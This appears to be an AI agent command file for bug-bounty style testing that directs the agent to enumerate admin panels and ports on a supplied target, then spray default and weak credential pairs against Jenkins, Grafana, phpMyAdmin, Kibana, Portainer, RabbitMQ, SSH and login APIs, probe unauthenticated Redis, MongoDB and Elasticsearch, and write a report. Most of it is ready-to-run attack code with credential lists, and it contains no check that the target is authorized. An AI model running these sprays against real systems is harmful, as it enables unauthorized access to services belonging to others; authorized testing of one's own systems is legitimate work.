# Default Credentials Testing

Target: $ARGUMENTS

Systematically test for default, weak, or vendor-shipped credentials across all admin panels, services, and components. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "default-credentials"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find all login panels and services exposed:

```bash
# Common admin panels
for path in /admin /admin/login /admin/index /administrator /wp-admin /wp-login.php \
  /login /signin /auth /user/login /account/login \
  /manager /management /console /control \
  /phpmyadmin /pma /dbadmin /mysql \
  /jenkins /jenkins/login \
  /grafana /grafana/login \
  /kibana /kibana/login \
  /prometheus \
  /actuator /actuator/health \
  /jmx-console /web-console /jmx \
  /h2-console \
  /sonar /sonarqube \
  /nexus \
  /artifactory \
  /gitlab /github \
  /portainer \
  /traefik /traefik/dashboard \
  /rancher \
  /vault \
  /rabbitmq \
  /redis \
  /mongo /mongodb; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "{TARGET_URL}$path" --max-time 5)
  [ "$code" != "000" ] && [ "$code" != "404" ] && echo "$code $path"
done

# Scan common service ports for exposed management UIs
for port in 22 23 21 25 3306 5432 6379 27017 9200 5601 3000 8080 8443 9090 15672 5672 2181 2888; do
  result=$(curl -s -o /dev/null -w "%{http_code}" "http://{TARGET_DOMAIN}:$port/" --max-time 3 2>/dev/null)
  [ "$result" != "000" ] && echo "Port $port: HTTP $result"
done
```

---

## Phase 3 — Attack

### Panel-Specific Default Credentials

Test each discovered panel with its vendor defaults:

```bash
# --- Jenkins ---
for creds in "admin:admin" "admin:password" "admin:" "jenkins:jenkins"; do
  u="${creds%%:*}"; p="${creds#*:}"
  code=$(curl -s -o /dev/null -w "%{http_code}" -u "$u:$p" "{TARGET_URL}/jenkins/api/json" --max-time 5)
  [ "$code" = "200" ] && echo "JENKINS DEFAULT CREDS: $creds"
done

# --- Grafana ---
for creds in "admin:admin" "admin:password" "admin:grafana" "admin:"; do
  u="${creds%%:*}"; p="${creds#*:}"
  resp=$(curl -s -X POST "{TARGET_URL}/grafana/login" \
    -H "Content-Type: application/json" \
    -d "{\"user\":\"$u\",\"password\":\"$p\"}" --max-time 5)
  echo "$resp" | grep -qi "logged in\|token\|redirect" && echo "GRAFANA DEFAULT CREDS: $creds"
done

# --- phpMyAdmin ---
for creds in "root:" "root:root" "root:toor" "root:password" "admin:admin" "pma:pma"; do
  u="${creds%%:*}"; p="${creds#*:}"
  resp=$(curl -s -X POST "{TARGET_URL}/phpmyadmin/index.php" \
    -d "pma_username=$u&pma_password=$p&server=1" --max-time 5)
  echo "$resp" | grep -qi "logout\|phpmyadmin\|databases" && echo "PHPMYADMIN: $creds"
done

# --- Kibana ---
for creds in "elastic:elastic" "admin:admin" "kibanaadmin:kibanaadmin" "elastic:changeme"; do
  u="${creds%%:*}"; p="${creds#*:}"
  code=$(curl -s -o /dev/null -w "%{http_code}" -u "$u:$p" "{TARGET_URL}/kibana/api/status" --max-time 5)
  [ "$code" = "200" ] && echo "KIBANA DEFAULT CREDS: $creds"
done

# --- Prometheus ---
code=$(curl -s -o /dev/null -w "%{http_code}" "{TARGET_URL}/prometheus/api/v1/status/config" --max-time 5)
[ "$code" = "200" ] && echo "PROMETHEUS: No auth required (open)"

# --- Portainer ---
for creds in "admin:admin" "admin:tryharder" "admin:password"; do
  u="${creds%%:*}"; p="${creds#*:}"
  resp=$(curl -s -X POST "{TARGET_URL}/portainer/api/auth" \
    -H "Content-Type: application/json" \
    -d "{\"Username\":\"$u\",\"Password\":\"$p\"}" --max-time 5)
  echo "$resp" | grep -q "jwt" && echo "PORTAINER DEFAULT CREDS: $creds"
done

# --- RabbitMQ Management ---
for creds in "guest:guest" "admin:admin" "admin:rabbitmq" "rabbitmq:rabbitmq"; do
  u="${creds%%:*}"; p="${creds#*:}"
  code=$(curl -s -o /dev/null -w "%{http_code}" -u "$u:$p" "http://{TARGET_DOMAIN}:15672/api/overview" --max-time 5)
  [ "$code" = "200" ] && echo "RABBITMQ DEFAULT CREDS: $creds"
done

# --- Redis (no auth) ---
result=$(redis-cli -h {TARGET_DOMAIN} -p 6379 PING 2>/dev/null)
[ "$result" = "PONG" ] && echo "REDIS: No auth required (open)"

# --- MongoDB (no auth) ---
result=$(mongo --host {TARGET_DOMAIN} --eval "db.adminCommand({listDatabases:1})" --quiet 2>/dev/null | head -3)
[ -n "$result" ] && echo "MONGODB: No auth — $result"

# --- Elasticsearch (no auth) ---
code=$(curl -s -o /dev/null -w "%{http_code}" "http://{TARGET_DOMAIN}:9200/_cat/indices" --max-time 5)
[ "$code" = "200" ] && echo "ELASTICSEARCH: No auth required (open)"

# --- H2 Console ---
code=$(curl -s -o /dev/null -w "%{http_code}" "{TARGET_URL}/h2-console/" --max-time 5)
[ "$code" = "200" ] && echo "H2 CONSOLE: Exposed at /h2-console/"

# --- Spring Boot Actuator (no auth) ---
code=$(curl -s -o /dev/null -w "%{http_code}" "{TARGET_URL}/actuator/env" --max-time 5)
[ "$code" = "200" ] && echo "ACTUATOR ENV: No auth required"
```

### Generic Web Login — Credential Spray

For any discovered login form:
```bash
TARGET_LOGIN="{TARGET_URL}/api/login"   # adjust per app

for creds in \
  "admin:admin" "admin:password" "admin:admin123" "admin:Admin123!" \
  "admin:123456" "admin:letmein" "admin:welcome" "admin:changeme" \
  "administrator:administrator" "administrator:password" \
  "root:root" "root:toor" "root:password" \
  "test:test" "test:password" "demo:demo" \
  "user:user" "user:password" "guest:guest" \
  "superuser:superuser" "operator:operator" \
  "sa:" "sa:sa" "sa:password"; do
  u="${creds%%:*}"; p="${creds#*:}"
  resp=$(curl -s -X POST "$TARGET_LOGIN" \
    -H "Content-Type: application/json" \
    -d "{\"username\":\"$u\",\"password\":\"$p\"}" \
    --max-time 5)
  # Success indicators — adjust per app
  if echo "$resp" | grep -qiE "token|access_token|dashboard|welcome|success|logged_in"; then
    echo "DEFAULT CREDS FOUND: $u:$p => $resp"
  fi
done
```

### SSH Default Credentials (if port 22 open)
```bash
for creds in "ubuntu:ubuntu" "root:root" "admin:admin" "pi:raspberry" "vagrant:vagrant" "ec2-user:ec2-user"; do
  u="${creds%%:*}"; p="${creds#*:}"
  sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 "$u@{TARGET_DOMAIN}" "id" 2>/dev/null \
    && echo "SSH DEFAULT: $creds"
done
```

---

## Phase 4 — Confirm

Confirmed if:
- Authentication succeeds (session token, cookie, or authenticated response returned)
- Service responds to commands without credentials
- Panel accessible without login prompt

---

## Phase 5 — Report

No confirmed findings: print "No default credentials confirmed on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Default Credentials — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Service/panel, default credentials confirmed, access level gained}

## Vulnerable Service
{URL or host:port}

## Credentials Confirmed
{username:password}

## Proof of Concept

### Curl Command
```bash
{exact authentication request}
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
{authentication success response — redact any sensitive tokens before sharing}
```

## Access Level Gained
{What the attacker can do with these credentials — e.g., "Full Grafana admin: read all dashboards, view datasource credentials, execute queries against internal databases"}

## Impact
{Concrete — "Attacker gains admin access to Grafana at /grafana, which has datasource connections to MySQL (admin-core) and Prometheus. Admin credentials for downstream services may be stored in datasources."}

## Severity Rationale
- H1 Scale: {Critical/High depending on service}
- CVSS v3: {vector} — Score: {score}

## Remediation
- Change default credentials immediately
- Restrict admin panel access to internal IP ranges or VPN only
- Disable unused services and management interfaces
- Audit all exposed services for authentication requirements
```

---

## Phase 6 — Self-Update

Append newly confirmed default credential pairs and service fingerprints to C:\Users\Harikrishna_Valugond\.claude\commands\default-credentials.md.
